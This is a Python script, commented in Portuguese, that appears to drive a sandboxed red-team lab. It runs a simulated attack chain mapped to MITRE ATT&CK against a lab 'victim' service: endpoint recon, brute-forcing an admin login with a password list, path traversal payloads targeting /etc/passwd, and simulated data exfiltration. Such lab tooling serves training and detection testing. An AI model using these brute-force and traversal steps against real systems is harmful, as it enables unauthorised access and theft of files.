"""
attacker/attack_chain.py — Cadeia de ataque simulada (Red Team), ética e em sandbox.

Executa TTPs contra o serviço-vítima, cada uma mapeada a uma técnica MITRE ATT&CK.
Nada disto é malware: são pedidos HTTP normais contra um alvo do próprio lab.

Fases:
  1. Recon         (T1595) — enumeração de endpoints
  2. Brute Force   (T1110) — tentativa de adivinhar credenciais
  3. Discovery     (T1083) — path traversal para descobrir ficheiros
  4. Exfil (sim)   (T1041) — simulação de extração após acesso
"""
from __future__ import annotations

import os
import time

import httpx

TARGET = os.getenv("TARGET", "http://victim:8000")
DELAY = float(os.getenv("ATTACK_DELAY", "0.3"))

# wordlist propositadamente pequena; a última entrada é a correta
PASSWORDS = ["123456", "admin", "letmein", "qwerty", "password", "password123"]


def wait_for_target(timeout: int = 60) -> None:
    """Espera que a vítima esteja de pé antes de atacar."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            if httpx.get(f"{TARGET}/health", timeout=3).status_code == 200:
                print(f"[attacker] alvo pronto: {TARGET}")
                return
        except httpx.HTTPError:
            pass
        time.sleep(2)
    raise RuntimeError("Alvo não respondeu a tempo.")


def phase_recon(client: httpx.Client) -> None:
    print("[T1595] Recon — a enumerar endpoints")
    for path in ("/", "/admin", "/files", "/login", "/backup", "/api"):
        try:
            client.get(f"{TARGET}{path}", timeout=5)
        except httpx.HTTPError:
            pass
        time.sleep(DELAY)


def phase_brute_force(client: httpx.Client) -> bool:
    print("[T1110] Brute Force — a tentar credenciais")
    for pw in PASSWORDS:
        r = client.post(f"{TARGET}/login", json={"username": "admin", "password": pw}, timeout=5)
        if r.status_code == 200:
            print(f"[T1110] credencial válida encontrada: admin/{pw}")
            return True
        time.sleep(DELAY)
    return False


def phase_discovery(client: httpx.Client) -> None:
    print("[T1083] Discovery — path traversal")
    for payload in ("readme.txt", "../../etc/passwd", "..%2f..%2fetc%2fpasswd"):
        try:
            client.get(f"{TARGET}/files", params={"name": payload}, timeout=5)
        except httpx.HTTPError:
            pass
        time.sleep(DELAY)


def phase_exfil(client: httpx.Client) -> None:
    print("[T1041] Exfiltration (simulada) — múltiplos GETs de dados")
    for _ in range(5):
        try:
            client.get(f"{TARGET}/files", params={"name": "data.csv"}, timeout=5)
        except httpx.HTTPError:
            pass
        time.sleep(DELAY)


def main() -> None:
    wait_for_target()
    with httpx.Client() as client:
        phase_recon(client)
        phase_brute_force(client)
        phase_discovery(client)
        phase_exfil(client)
    print("[attacker] cadeia de ataque concluída.")


if __name__ == "__main__":
    main()
